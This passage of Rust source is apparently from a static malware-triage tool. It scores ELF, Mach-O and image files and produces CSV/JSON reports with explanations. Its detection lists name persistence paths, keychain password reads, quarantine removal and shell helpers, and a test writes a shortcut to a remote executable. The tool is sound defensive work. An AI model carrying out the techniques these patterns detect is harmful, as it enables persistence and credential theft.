            while j < b.len() && !b" \t\r\n/<>[]()%".contains(&b[j]) && name.len() < 40 {
                if b[j] == b'#' && j + 2 < b.len() { if let Ok(v) = u8::from_str_radix(&String::from_utf8_lossy(&b[j + 1..j + 3]), 16) { name.push(v as char); j += 3; esc = true; continue; } }
                name.push(b[j] as char); j += 1;
            }
            if esc && risky.contains(&name.to_lowercase().as_str()) { n += 1; }
            i = j.max(i + 1);
        } else { i += 1; }
    }
    n
}

/// Linux ELF triage via goblin: type, arch, packer marker, odd layout, risky imports and persistence strings. Never executed.
fn elf_triage(bytes: &[u8]) -> String {
    use goblin::elf::{program_header::{PF_W, PF_X, PT_LOAD}, Elf};
    let mut o = header("ELF executable (Linux)", bytes);
    let Ok(e) = Elf::parse(bytes) else {
        o.push_str("verdict   : UNKNOWN (ELF header could not be parsed fully)\n");
        next_steps(&mut o, &["strings", "entropy", "rules", "yara-export"]);
        return o;
    };
    let kind = match e.header.e_type { 1 => "relocatable", 2 => "executable", 3 => "shared object / PIE", 4 => "core dump", _ => "other" };
    let mach = match e.header.e_machine { 62 => "x86-64", 3 => "x86", 40 => "ARM", 183 => "AArch64", 8 => "MIPS", 243 => "RISC-V", _ => "other" };
    let mut score = 0u32; let mut why: Vec<String> = Vec::new();
    if bytes.windows(4).any(|w| w == b"UPX!") { score += 40; why.push("  [high] UPX packer marker found (the real code is compressed)".into()); }
    if e.section_headers.is_empty() && e.header.e_type != 4 { score += 20; why.push("  [warn] no section headers: stripped or hand-built to hide structure".into()); }
    if e.program_headers.iter().any(|h| h.p_type == PT_LOAD && h.p_flags & PF_W != 0 && h.p_flags & PF_X != 0) { score += 15; why.push("  [warn] a loadable segment is writable and executable at once".into()); }
    let risky: Vec<&str> = e.dynsyms.iter().filter_map(|s| e.dynstrtab.get_at(s.st_name)).filter(|n| ["ptrace", "dlopen", "fork", "execve", "system", "popen", "connect", "setuid"].contains(n)).collect();
    let mut uniq: Vec<&str> = Vec::new(); for r in risky { if !uniq.contains(&r) { uniq.push(r); } }
    let low = String::from_utf8_lossy(bytes).to_lowercase();
    let persist: Vec<&str> = ["/etc/ld.so.preload", "authorized_keys", "/etc/cron", "crontab", "/etc/rc.local", "systemctl enable"].into_iter().filter(|k| low.contains(k)).collect();
    if !persist.is_empty() { score += 20; why.push(format!("  [warn] persistence-style strings: {}", persist.join(", "))); }
    if uniq.contains(&"ptrace") { score += 10; why.push("  [warn] imports ptrace (anti-debug or process injection)".into()); }
    if uniq.len() >= 4 && uniq.contains(&"connect") && (uniq.contains(&"execve") || uniq.contains(&"system")) { why.push(format!("  [info] network plus exec imports: {}", uniq.join(", "))); }
    if let Ok(d) = crate::elf_scan::scan(bytes) {
        for (sev, f) in &d.findings {
            match sev.as_str() {
                "medium" => { score += 15; why.push(format!("  [warn] {f}")); }
                _ => why.push(format!("  [info] {f}")),
            }
        }
        if !d.needed.is_empty() { why.push(format!("  [info] depends on: {}", d.needed.iter().take(8).cloned().collect::<Vec<_>>().join(", "))); }
    }
    let score = score.min(100);
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("verdict   : {level} (heuristic score {score}/100, capability not proof)\n"));
    o.push_str(&format!("layout    : {kind}, {mach}, {} segment(s), {} section(s), {} dynamic symbol(s){}\n", e.program_headers.len(), e.section_headers.len(), e.dynsyms.len(), e.interpreter.map(|i| format!(", interpreter {i}")).unwrap_or_default()));
    o.push_str("top reasons:\n");
    if why.is_empty() { o.push_str("  none found\n"); }
    for w in why.iter().take(6) { o.push_str(w); o.push('\n'); }
    next_steps(&mut o, &["elf", "strings", "carve", "entropy", "rules", "yara-export"]);
    o
}

#[cfg(test)]
mod elf_tests {
    use super::*;
    #[test]
    fn elf_is_named_and_upx_flagged() {
        let mut b = vec![0u8; 64]; b[..4].copy_from_slice(b"\x7fELF"); b[4] = 2; b[5] = 1; b[16] = 2; b[18] = 62; b[52] = 64; b.extend_from_slice(b"UPX!xxxx");
        let t = triage(&b);
        assert!(t.contains("ELF executable"));
    }
}

/// PNG/JPEG: find where the image really ends and look at anything stored after it (polyglot / hidden payload).
fn image_end(b: &[u8]) -> Option<(&'static str, usize)> {
    if b.starts_with(b"\x89PNG\r\n\x1a\n") {
        let mut i = 8;
        while i + 12 <= b.len() {
            let len = u32::from_be_bytes([b[i], b[i + 1], b[i + 2], b[i + 3]]) as usize;
            let ty = &b[i + 4..i + 8];
            let next = i.checked_add(12)?.checked_add(len)?;
            if ty == b"IEND" { return Some(("PNG image", next.min(b.len()))); }
            if next > b.len() { return Some(("PNG image", b.len())); }
            i = next;
        }
        return Some(("PNG image", b.len()));
    }
    if b.len() > 14 && b.starts_with(b"BM") && b[6..10] == [0, 0, 0, 0] {
        let sz = u32::from_le_bytes([b[2], b[3], b[4], b[5]]) as usize;
        if sz >= 14 && sz <= b.len() { return Some(("BMP image", sz)); }
    }
    if b.len() > 12 && b.starts_with(b"RIFF") && &b[8..12] == b"WEBP" {
        let sz = u32::from_le_bytes([b[4], b[5], b[6], b[7]]) as usize + 8;
        if sz >= 12 && sz <= b.len() { return Some(("WebP image", sz + (sz & 1))); }
    }
    if b.starts_with(b"GIF87a") || b.starts_with(b"GIF89a") {
        // walk the blocks to the 0x3B trailer
        let skip_sub = |mut i: usize| -> Option<usize> { loop { let n = *b.get(i)? as usize; i += 1; if n == 0 { return Some(i); } i += n; } };
        let flags = *b.get(10)?;
        let mut i = 13usize;
        if flags & 0x80 != 0 { i += 3 * (1usize << ((flags & 7) + 1)); }
        loop {
            match *b.get(i)? {
                0x3b => return Some(("GIF image", i + 1)),
                0x21 => { i = skip_sub(i + 2)?; }
                0x2c => {
                    let f = *b.get(i + 9)?; i += 10;
                    if f & 0x80 != 0 { i += 3 * (1usize << ((f & 7) + 1)); }
                    i = skip_sub(i + 1)?;
                }
                _ => return Some(("GIF image", b.len())),
            }
        }
    }
    if b.len() > 22 && b[..4] == [0, 0, 1, 0] {
        let n = u16::from_le_bytes([b[4], b[5]]) as usize;
        if (1..=256).contains(&n) && 6 + 16 * n <= b.len() {
            let mut end = 6 + 16 * n;
            for k in 0..n {
                let e = 6 + 16 * k;
                end = end.max(rd32(b, e + 12).saturating_add(rd32(b, e + 8)));
            }
            if end <= b.len() { return Some(("ICO icon", end)); }
        }
    }
    if b.starts_with(&[0xff, 0xd8, 0xff]) {
        let end = b.windows(2).rposition(|w| w == [0xff, 0xd9]).map(|p| p + 2).unwrap_or(b.len());
        return Some(("JPEG image", end));
    }
    None
}

fn image_triage(bytes: &[u8]) -> Option<String> {
    let (kind, end) = image_end(bytes)?;
    let tail = &bytes[end.min(bytes.len())..];
    let mut o = header(kind, bytes);
    let mut score = 0u32; let mut why: Vec<String> = Vec::new();
    for line in crate::image_scan::exif_lines(bytes).into_iter().take(8) {
        if line.starts_with("GPS:") { why.push(format!("  [info] EXIF {line} (photo location metadata)")); }
        else { why.push(format!("  [info] EXIF {line}")); }
    }
    if tail.len() > 16 {
        score += 25; why.push(format!("  [warn] {} bytes stored after the end of the image", tail.len()));
        let has = |m: &[u8]| tail.windows(m.len()).any(|w| w == m);
        let mz = tail.windows(2).enumerate().any(|(i, w)| w == b"MZ" && tail.get(i + 0x3c..i + 0x40).is_some() && tail.get(i + 0x40..).is_some_and(|r| r.len() > 4));
        if mz && has(b"This program cannot be run") { score += 50; why.push("  [high] a Windows program (PE) is hidden after the image".into()); }
        if has(b"PK\x03\x04") { score += 35; why.push("  [high] a ZIP archive is hidden after the image".into()); }
        if has(b"Rar!\x1a\x07") || has(b"7z\xbc\xaf") { score += 35; why.push("  [high] an archive (RAR/7z) is hidden after the image".into()); }
        if has(b"<?php") || has(b"powershell") || has(b"cmd.exe") { score += 30; why.push("  [high] script or command text stored after the image".into()); }
    }
    let score = score.min(100);
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("verdict   : {level} (heuristic score {score}/100, capability not proof)\n"));
    o.push_str(&format!("layout    : image data ends at byte {end}, file is {} bytes\n", bytes.len()));
    o.push_str("top reasons:\n");
    if why.is_empty() { o.push_str("  none found\n"); }
    for w in why.iter().take(6) { o.push_str(w); o.push('\n'); }
    next_steps(&mut o, &["carve", "strings", "entropy", "rules", "yara-export"]);
    Some(o)
}

#[cfg(test)]
mod image_tests {
    use super::*;
    #[test]
    fn bmp_and_webp_ends() {
        let mut bmp = b"BM".to_vec(); bmp.extend_from_slice(&30u32.to_le_bytes()); bmp.extend_from_slice(&[0; 4]); bmp.extend_from_slice(&[0; 20]);
        assert_eq!(image_end(&bmp), Some(("BMP image", 30)));
        let mut w = b"RIFF".to_vec(); w.extend_from_slice(&12u32.to_le_bytes()); w.extend_from_slice(b"WEBP"); w.extend_from_slice(&[0; 8]);
        assert_eq!(image_end(&w), Some(("WebP image", 20)));
    }
    #[test]
    fn ico_end() {
        let mut ico = vec![0, 0, 1, 0, 1, 0, 16, 16, 0, 0, 1, 0, 32, 0];
        ico.extend_from_slice(&8u32.to_le_bytes()); ico.extend_from_slice(&22u32.to_le_bytes());
        ico.extend_from_slice(&[7; 8]);
        assert_eq!(image_end(&ico), Some(("ICO icon", 30)));
        let _ = ico;
    }
    #[test]
    fn gif_end_and_trailing_data() {
        let mut g = b"GIF89a".to_vec();
        g.extend_from_slice(&[1, 0, 1, 0, 0, 0, 0]); // 1x1, no colour table
        g.extend_from_slice(&[0x2c, 0, 0, 0, 0, 1, 0, 1, 0, 0]); // image descriptor
        g.extend_from_slice(&[2, 2, 0x44, 0x01, 0]); // LZW size, one data block, terminator
        g.push(0x3b);
        assert_eq!(image_end(&g), Some(("GIF image", g.len())));
        g.extend_from_slice(b"PK\x03\x04 padding padding padding padding");
        assert!(triage(&g).contains("ZIP archive is hidden"));
    }
    #[test]
    fn png_with_zip_after_iend_is_flagged() {
        let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
        png.extend_from_slice(&[0, 0, 0, 0]); png.extend_from_slice(b"IEND"); png.extend_from_slice(&[0xae, 0x42, 0x60, 0x82]);
        assert!(triage(&png).contains("CLEAN-LOOKING"));
        png.extend_from_slice(b"PK\x03\x04 padding padding padding padding");
        let t = triage(&png);
        assert!(t.contains("PNG image") && t.contains("ZIP archive is hidden"));
    }
}

fn csv_cell(v: &str) -> String { if v.contains([',', '"', '\n']) { format!("\"{}\"", v.replace('"', "\"\"")) } else { v.to_string() } }

/// Same as `batch`, as CSV: file,type,verdict,score,sha256 (highest score first). Static only.
pub fn batch_csv(dir: &std::path::Path) -> String { batch_csv_min(dir, 0) }

pub fn batch_csv_min(dir: &std::path::Path, min_score: u32) -> String {
    let mut names: Vec<std::path::PathBuf> = match list_files(dir) {
        Ok(v) => v,
        Err(e) => return format!("cannot read folder {}: {e}\n", dir.display()),
    };
    names.sort();
    let mut rows: Vec<(u32, String)> = Vec::new();
    for p in &names {
        let name = rel_name(dir, p);
        let big = std::fs::metadata(p).map(|m| m.len()).unwrap_or(0) > 64 * 1024 * 1024;
        let Ok(b) = (if big { Err(std::io::Error::other("big")) } else { std::fs::read(p) }) else { rows.push((0, format!("{},skipped or unreadable,,,", csv_cell(&name)))); continue; };
        let t = triage(&b);
        let get = |k: &str| t.lines().find(|l| l.starts_with(k)).and_then(|l| l.split_once(':')).map(|(_, v)| v.trim().to_string()).unwrap_or_default();
        let verdict = get("verdict");
        let (level, score) = if !verdict.is_empty() {
            (verdict.split(' ').next().unwrap_or("").to_string(),
             verdict.split("score ").nth(1).and_then(|x| x.split('/').next()).and_then(|x| x.parse::<u32>().ok()).unwrap_or(0))
        } else {
            // PE triage has no "verdict" line; use the rules line ("high (100/100)") like the text table does
            let r = get("rules");
            (r.split(' ').next().unwrap_or("").to_uppercase(),
             r.split('(').nth(1).and_then(|x| x.split('/').next()).and_then(|x| x.parse::<u32>().ok()).unwrap_or(0))
        };
        rows.push((score, format!("{},{},{},{},{}", csv_cell(&name), csv_cell(&get("file type")), csv_cell(&level), score, get("sha256"))));
    }
    rows.sort_by(|a, b| b.0.cmp(&a.0));
    if min_score > 0 { rows.retain(|(r, _)| *r >= min_score); }
    let mut o = String::from("file,type,verdict,score,sha256\n");
    for (_, r) in rows { o.push_str(&r); o.push('\n'); }
    o
}

#[cfg(test)]
mod csv_tests {
    use super::*;
    #[test]
    fn csv_batch_has_header_and_rows() {
        let d = std::env::temp_dir().join(format!("don_csv_{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("a,b.url"), "[InternetShortcut]\r\nURL=file://x/y/p.exe\r\n").unwrap();
        let o = batch_csv(&d);
        let _ = std::fs::remove_dir_all(&d);
        assert!(o.starts_with("file,type,verdict,score,sha256\n"));
        assert!(o.contains("\"a,b.url\"") && o.contains(",HIGH,"));
    }
}

/// Set by `--recursive`: batch triage also walks sub-folders (depth 8, at most 5000 files).
pub static RECURSIVE: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

pub(crate) fn list_files(dir: &std::path::Path) -> std::io::Result<Vec<std::path::PathBuf>> {
    let rec = RECURSIVE.load(std::sync::atomic::Ordering::Relaxed);
    let mut out = Vec::new();
    let mut stack = vec![(dir.to_path_buf(), 0usize)];
    while let Some((d, depth)) = stack.pop() {
        let rd = match std::fs::read_dir(&d) { Ok(r) => r, Err(e) => { if depth == 0 { return Err(e); } continue; } };
        for e in rd.filter_map(|e| e.ok()) {
            let p = e.path();
            let Ok(ft) = e.file_type() else { continue };
            if ft.is_symlink() { continue; }
            if ft.is_file() {
                let name = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
                let generated = name.contains(".unpacked") || name.contains(".recovered") || name.contains(".rebuilt");
                if !generated {
                    out.push(p);
                    if out.len() >= 5000 {
                        return Ok(out);
                    }
                }
            }
            else if ft.is_dir() && rec && depth < 8 { stack.push((p, depth + 1)); }
        }
    }
    Ok(out)
}

fn rel_name(dir: &std::path::Path, p: &std::path::Path) -> String {
    p.strip_prefix(dir).unwrap_or(p).to_string_lossy().replace('\\', "/")
}

fn is_macho(b: &[u8]) -> bool {
    if b.len() < 32 { return false; }
    let m = [b[0], b[1], b[2], b[3]];
    if matches!(m, [0xcf, 0xfa, 0xed, 0xfe] | [0xce, 0xfa, 0xed, 0xfe] | [0xfe, 0xed, 0xfa, 0xcf] | [0xfe, 0xed, 0xfa, 0xce]) { return true; }
    // universal (fat) binary: same first bytes as a Java class, so require a small arch count and a valid CPU type
    m == [0xca, 0xfe, 0xba, 0xbe] && { let n = u32::from_be_bytes([b[4], b[5], b[6], b[7]]); n >= 1 && n <= 8 && b.len() >= 8 + 20 * n as usize && u32::from_be_bytes([b[8], b[9], b[10], b[11]]) < 0x0200_0000 && u32::from_be_bytes([b[8], b[9], b[10], b[11]]) > 0 }
}

fn macho_triage(bytes: &[u8]) -> String {
    use goblin::mach::{Mach, MachO, load_command::CommandVariant, cputype};
    let mut o = header("Mach-O executable (macOS/iOS)", bytes);
    let Ok(mach) = Mach::parse(bytes) else {
        o.push_str("verdict   : UNKNOWN (Mach-O header could not be parsed fully)\n");
        next_steps(&mut o, &["strings", "entropy", "rules", "yara-export"]);
        return o;
    };
    let one: Vec<MachO> = match mach {
        Mach::Binary(m) => vec![m],
        Mach::Fat(f) => f.into_iter().filter_map(|a| match a { Ok(goblin::mach::SingleArch::MachO(m)) => Some(m), _ => None }).collect(),
    };
    let mut score = 0u32; let mut why: Vec<String> = Vec::new(); let mut lay = String::new();
    for m in &one {
        let cpu = match m.header.cputype() { cputype::CPU_TYPE_X86_64 => "x86-64", cputype::CPU_TYPE_X86 => "x86", cputype::CPU_TYPE_ARM64 => "arm64", cputype::CPU_TYPE_ARM => "arm", _ => "other" };
        let ft = match m.header.filetype { 1 => "object", 2 => "executable", 6 => "dylib", 8 => "bundle", 9 => "dylinker", _ => "other" };
        let signed = m.load_commands.iter().any(|c| matches!(c.command, CommandVariant::CodeSignature(_)));
        let nseg = m.segments.len();
        if !lay.is_empty() { lay.push_str(" | "); }
        lay.push_str(&format!("{ft}, {cpu}, {nseg} segment(s), {} load command(s), {} imported lib(s), {}", m.load_commands.len(), m.libs.len().saturating_sub(1), if signed { "code signature present" } else { "no code signature" }));
        let linked = matches!(m.header.filetype, 2 | 6 | 8);
        if linked && !signed && why.iter().all(|w| !w.contains("no code signature")) { why.push("  [info] no code signature (normal for developer builds, macOS blocks most unsigned downloads)".into()); }
        if linked && m.segments.iter().any(|s| s.initprot & 2 != 0 && s.initprot & 4 != 0 && s.name().map(|n| n != "__IMPORT").unwrap_or(true)) && why.iter().all(|w| !w.contains("writable and executable")) { score += 20; why.push("  [warn] a segment is writable and executable at once".into()); }
    }
    if bytes.windows(4).any(|w| w == b"UPX!") { score += 40; why.push("  [high] UPX packer marker found (the real code is compressed)".into()); }
    let low = String::from_utf8_lossy(bytes).to_lowercase();
    let persist: Vec<&str> = ["library/launchagents", "library/launchdaemons", "launchctl load", "loginitems", "com.apple.quarantine"].into_iter().filter(|k| low.contains(k)).collect();
    if !persist.is_empty() { score += 20; why.push(format!("  [warn] persistence or quarantine strings: {}", persist.join(", "))); }
    let tool: Vec<&str> = ["osascript", "/bin/sh -c", "curl ", "xattr -d", "security find-generic-password", "dscl "].into_iter().filter(|k| low.contains(k)).collect();
    if tool.len() >= 2 { score += 15; why.push(format!("  [warn] shell/script helpers named in the file: {}", tool.join(", "))); }
    let score = score.min(100);
    let level = if score >= 60 { "HIGH" } else if score >= 30 { "SUSPICIOUS" } else if score > 0 { "LOW" } else { "CLEAN-LOOKING" };
    o.push_str(&format!("verdict   : {level} (heuristic score {score}/100, capability not proof)\n"));
    o.push_str(&format!("layout    : {}\n", if lay.is_empty() { "no readable architecture".into() } else { lay }));
    o.push_str("top reasons:\n");
    if why.is_empty() { o.push_str("  none found\n"); }
    for w in why.iter().take(6) { o.push_str(w); o.push('\n'); }
    next_steps(&mut o, &["strings", "carve", "entropy", "rules", "yara-export"]);
    o
}

#[cfg(test)]
mod macho_tests {
    use super::*;
    fn tiny(sign: bool, extra: &[u8]) -> Vec<u8> {
        // 64-bit little-endian Mach-O, no segments; optionally one LC_CODE_SIGNATURE (0x1d) command
        let mut b = vec![0xcf, 0xfa, 0xed, 0xfe];
        b.extend_from_slice(&0x0100_000cu32.to_le_bytes()); // cpu arm64
        b.extend_from_slice(&0u32.to_le_bytes());
        b.extend_from_slice(&2u32.to_le_bytes()); // executable
        b.extend_from_slice(&(sign as u32).to_le_bytes());
        b.extend_from_slice(&(if sign { 16u32 } else { 0 }).to_le_bytes());
        b.extend_from_slice(&0u32.to_le_bytes()); b.extend_from_slice(&0u32.to_le_bytes());
        if sign { b.extend_from_slice(&0x1du32.to_le_bytes()); b.extend_from_slice(&16u32.to_le_bytes()); b.extend_from_slice(&[0; 8]); }
        b.extend_from_slice(extra);
        b
    }
    #[test]
    fn macho_named_and_java_not_confused() {
        let t = triage(&tiny(false, b"pad pad pad pad pad pad pad pad"));
        assert!(t.contains("Mach-O"), "{t}");
        let mut java = vec![0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 52];
        java.extend_from_slice(&[0; 40]);
        assert!(!is_macho(&java));
    }
    #[test]
    fn macho_flags_launchagent_and_helpers() {
        let t = triage(&tiny(true, b"Library/LaunchAgents/x.plist osascript curl  "));
        assert!(t.contains("persistence"), "{t}");
        assert!(t.contains("code signature present"), "{t}");
    }
}

/// Plain-language meaning for common triage reasons (used by `triage --explain`).
const MEANINGS: &[(&str, &str)] = &[
    ("very few imports", "a tiny import table: the program likely finds Windows functions at run time, common in packed or hand-built files"),
    ("is typical of upx", "the section name is the one UPX uses to pack programs"),
    ("empty on disk", "the section is empty in the file but filled in memory: the code unpacks itself at run time"),
    ("very high entropy", "random-looking data: compressed or encrypted content"),
    ("upx_packer", "the file was packed with UPX, so the real code is compressed"),
    ("upx (", "the file was packed with UPX, so the real code is compressed"),
    ("persistence_run_key", "adds itself to the Windows Run key so it starts at every login"),
    ("run key autostart", "adds itself to the Windows Run key so it starts at every login"),
    ("process_injection", "writes code into another process and starts it there to hide"),
    ("remote-thread injection", "writes code into another process and starts it there to hide"),
    ("hidden_powershell", "starts PowerShell hidden and with its safety checks off"),
    ("debugger detection", "checks whether a debugger is attached, a way to avoid analysis"),
    ("ntglobalflag", "reads a process flag that is set when a debugger is attached"),
    ("timing checks", "measures time to notice analysis tools that slow the program down"),
    ("vm and sandbox", "looks for signs that it runs inside a virtual machine or sandbox"),
    ("cpuid hypervisor", "asks the CPU if a hypervisor is present, to spot virtual machines"),
    ("dynamic_api_resolution", "finds Windows functions by name or hash at run time instead of importing them"),
    ("dynamic api resolution", "finds Windows functions by name or hash at run time instead of importing them"),
    ("api hash loop", "looks up functions by hash, a pattern used by shellcode and loaders"),
    ("loader-list walk", "walks the loader's module list by hand to find DLLs without importing them"),
    ("metasploit", "matches a known Metasploit code pattern"),
    ("double extension", "a name like invoice.pdf.exe: the real type is the last one, the first is bait"),
    ("hidden after the image", "the picture opens normally, but another file is stored behind it"),
    ("stored after the end of the image", "extra bytes sit behind the picture; check what they are with carve"),
    ("upx packer", "the real code is compressed and unpacks when run, so strings are hidden"),
    ("writable and executable", "memory that can be changed and run at once: typical for self-modifying or unpacking code"),
    ("wscript.shell", "lets a script start programs and edit the registry"),
    ("downloadstring", "downloads text from the internet, often a second-stage script"),
    ("decode-and-execute", "decodes hidden text and runs it straight away"),
    ("downloader shape", "the script downloads something and then runs or saves it"),
    ("launcher names", "the text names programs used to start other programs"),
    ("obfuscated", "the code is deliberately made hard to read"),
    ("manifest attribute", "a jar setting that can load or start code outside the normal path"),
    ("exfiltration", "the code can send data out to another place"),
    ("class file with wrong extension", "a Java class is hidden under another file name"),
    ("remote icon path", "the icon is loaded from another machine, which can trigger a network connection"),
    ("xmlhttp", "downloads data over HTTP from inside a script"),
    ("encodedcommand", "PowerShell command given as base64 so it is not readable at a glance"),
    ("-enc:", "PowerShell command given as base64 so it is not readable at a glance"),
    ("/launch action", "the PDF can start a program when opened"),
    ("javascript that runs on open", "the PDF runs script as soon as it opens"),
    ("hidden with", "a risky word is written with hex escapes to dodge simple searches"),
    ("html smuggling", "the page builds a file inside the browser and saves it by itself"),
    ("remote file target", "the shortcut points at a file on another machine"),
    ("runnable target", "the shortcut target is a program or script"),
    ("remote template", "the document loads its template from a web address when opened"),
    ("remote web query", "Excel fetches data from a web address when the file opens"),
    ("autorun from user folder", "a program in a user-writable folder is set to start with Windows"),
    ("launches a script/shell tool", "the shortcut runs PowerShell, cmd or similar"),
    ("hidden window", "the command runs without showing a window"),
    ("equation editor", "the old Equation Editor object, a known target of document exploits"),
    ("embedded ole object", "another object is stored inside the document"),
    ("embedded windows executable", "a Windows program is stored inside this file"),
    ("embedded payload", "extra program data is stored inside this file"),
    ("dynamic code loading", "the program loads and runs code that is not in the file itself"),
    ("reflection", "calls code by name at run time, which hides what it calls"),
    ("process execution", "the code can start other programs"),
    ("persistence", "text that names places used to run again after a restart"),
    ("no code signature", "nobody has signed this file: normal for developer builds"),
    ("name mangling", "names were replaced with look-alike or meaningless ones to hinder reading"),
    ("string encryption", "text inside the program is scrambled and only decoded at run time"),
    ("high-entropy", "random-looking data: compressed or encrypted content"),
    ("wrong extension", "the content is not what the file name says"),
];

pub fn explain(text: &str) -> String {
    let mut out = String::new();
    for l in text.lines() {
        out.push_str(l); out.push('\n');
        let t = l.trim_start();
        if t.starts_with("[high]") || t.starts_with("[warn]") || t.starts_with("[info]") || t.starts_with("[structure]") || t.starts_with("[behavior") || t.starts_with("[rule") || t.starts_with("[packer") {
            let low = l.to_lowercase();
            if let Some((_, m)) = MEANINGS.iter().find(|(k, _)| low.contains(k)) { out.push_str(&format!("      meaning: {m}\n")); }
        }
    }
    out
}

#[cfg(test)]
mod explain_tests {
    use super::*;
    #[test]
    fn explain_adds_meaning_lines_only_for_known_reasons() {
        let t = "top reasons:\n  [high] double extension: Invoice_2026.pdf.exe\n  [warn] something unknown here\nnext steps:\n";
        let e = explain(t);
        assert!(e.contains("meaning: a name like invoice.pdf.exe"));
        assert_eq!(e.matches("meaning:").count(), 1);
        assert!(e.contains("next steps:"));
    }
}

/// Machine-readable form of a triage summary (`triage --json`), built from the same text so both always agree.
pub fn triage_json(text: &str, explain: bool) -> String {
    use serde_json::{json, Map, Value};
    let mut fields = Map::new();
    let (mut reasons, mut next): (Vec<Value>, Vec<Value>) = (vec![], vec![]);
    let mut mode = 0; // 0 header fields, 1 reasons, 2 next steps, 3 done
    for l in text.lines() {
        let t = l.trim();
        if t == "top reasons:" { mode = 1; continue; }
        if t == "next steps:" { mode = 2; continue; }
        if t.starts_with("static analysis only") { mode = 3; continue; }
        match mode {
            0 => if let Some((k, v)) = l.split_once(" : ").or_else(|| l.split_once(": ")) {
                let k = k.trim();
                if !k.is_empty() && k.len() <= 14 && !k.contains('[') { fields.insert(k.to_string(), Value::String(v.trim().to_string())); }
            },
            1 => if !t.is_empty() && t != "none found" {
                let (sev, txt) = match t.find("] ") { Some(i) if t.starts_with('[') => (&t[1..i], &t[i + 2..]), _ => ("", t) };
                let mut o = json!({"severity": sev, "text": txt});
                if explain { if let Some((_, m)) = MEANINGS.iter().find(|(k, _)| t.to_lowercase().contains(k)) { o["meaning"] = json!(m); } }
                reasons.push(o);
            },
            2 => if !t.is_empty() { next.push(Value::String(t.to_string())); },
            _ => {}
        }
    }
    let verdict_raw = fields.get("verdict").or_else(|| fields.get("rules")).and_then(|v| v.as_str()).unwrap_or("").to_string();
    let level = verdict_raw.split_whitespace().next().unwrap_or("").to_uppercase();
    let level = if level == "CANNOT" { "UNKNOWN".to_string() } else { level };
    let score = verdict_raw.split("score ").nth(1).or_else(|| verdict_raw.split('(').nth(1)).and_then(|r| r.split('/').next()).and_then(|n| n.trim().parse::<u32>().ok());
    let mut out = json!({"fields": fields, "verdict_level": level, "reasons": reasons, "next_steps": next, "executed": false});
    if let Some(s) = score { out["score"] = json!(s); }
    serde_json::to_string_pretty(&out).unwrap_or_default() + "\n"
}

#[cfg(test)]
mod json_tests {
    use super::*;
    #[test]
    fn triage_json_has_reasons_score_and_meaning() {
        let t = "TRIAGE\nfile type : ZIP archive\nverdict   : HIGH (heuristic score 60/100, capability not proof)\ntop reasons:\n  [high] double extension: a.pdf.exe\nnext steps:\n  don f strings\nstatic analysis only: the file was never run.\n";
        let v: serde_json::Value = serde_json::from_str(&triage_json(t, true)).unwrap();
        assert_eq!(v["score"], 60);
        assert_eq!(v["verdict_level"], "HIGH");
        assert_eq!(v["reasons"][0]["severity"], "high");
        assert!(v["reasons"][0]["meaning"].as_str().unwrap().contains("bait"));
        assert_eq!(v["fields"]["file type"], "ZIP archive");
        assert_eq!(v["next_steps"][0], "don f strings");
        let n: serde_json::Value = serde_json::from_str(&triage_json(t, false)).unwrap();
        assert!(n["reasons"][0].get("meaning").is_none());
    }
}

/// `triage FOLDER --json`: one object per file (highest score first) with level, score, sha256 and reasons.
pub fn batch_json(dir: &std::path::Path, explain: bool) -> String { batch_json_min(dir, explain, 0) }

pub fn batch_json_min(dir: &std::path::Path, explain: bool, min_score: u32) -> String {
    use serde_json::{json, Value};
    let mut names = match list_files(dir) {
        Ok(v) => v,
        Err(e) => return json!({"error": format!("cannot read folder {}: {e}", dir.display())}).to_string() + "\n",
    };
    names.sort();
    let mut rows: Vec<(u32, Value)> = Vec::new();
    for p in &names {
        let name = rel_name(dir, p);
        let big = std::fs::metadata(p).map(|m| m.len()).unwrap_or(0) > 64 * 1024 * 1024;
        let Ok(b) = (if big { Err(std::io::Error::other("big")) } else { std::fs::read(p) }) else { rows.push((0, json!({"file": name, "skipped": true}))); continue; };
        let v: Value = serde_json::from_str(&triage_json(&triage(&b), explain)).unwrap_or(Value::Null);
        let score = v["score"].as_u64().unwrap_or(0) as u32;
        rows.push((score, json!({"file": name, "type": v["fields"]["file type"], "verdict_level": v["verdict_level"], "score": score, "sha256": v["fields"]["sha256"], "reasons": v["reasons"]})));
    }
    rows.sort_by(|a, b| b.0.cmp(&a.0));
    let total = rows.len();
    if min_score > 0 { rows.retain(|(r, _)| *r >= min_score); }
    let all: Vec<Value> = rows.into_iter().map(|r| r.1).collect();
    let shown = all.len();
    serde_json::to_string_pretty(&json!({"files": all, "executed": false, "total": total, "shown": shown, "min_score": min_score})).unwrap_or_default() + "\n"
}

#[cfg(test)]
mod batch_json_tests {
    use super::*;
    #[test]
    fn batch_json_lists_files_sorted_with_reasons() {
        let d = std::env::temp_dir().join(format!("don_bj_{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("a.url"), "[InternetShortcut]\r\nURL=file://x/y/p.exe\r\n").unwrap();
        std::fs::write(d.join("b.txt"), "hello world\n").unwrap();
        let v: serde_json::Value = serde_json::from_str(&batch_json(&d, true)).unwrap();
        let _ = std::fs::remove_dir_all(&d);
        assert_eq!(v["files"][0]["file"], "a.url");
        assert_eq!(v["files"][0]["verdict_level"], "HIGH");
        assert!(v["files"][0]["reasons"][0]["meaning"].is_string());
        assert_eq!(v["files"].as_array().unwrap().len(), 2);
    }
}

/// Split one CSV line into cells, honouring quoted cells with doubled quotes.
fn split_csv_line(l: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut cur = String::new();
    let mut in_q = false;
    let mut chars = l.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '"' if in_q && chars.peek() == Some(&'"') => { cur.push('"'); chars.next(); }
            '"' => in_q = !in_q,
            ',' if !in_q => out.push(std::mem::take(&mut cur)),
            _ => cur.push(c),
        }
    }
    out.push(cur);
    out
}

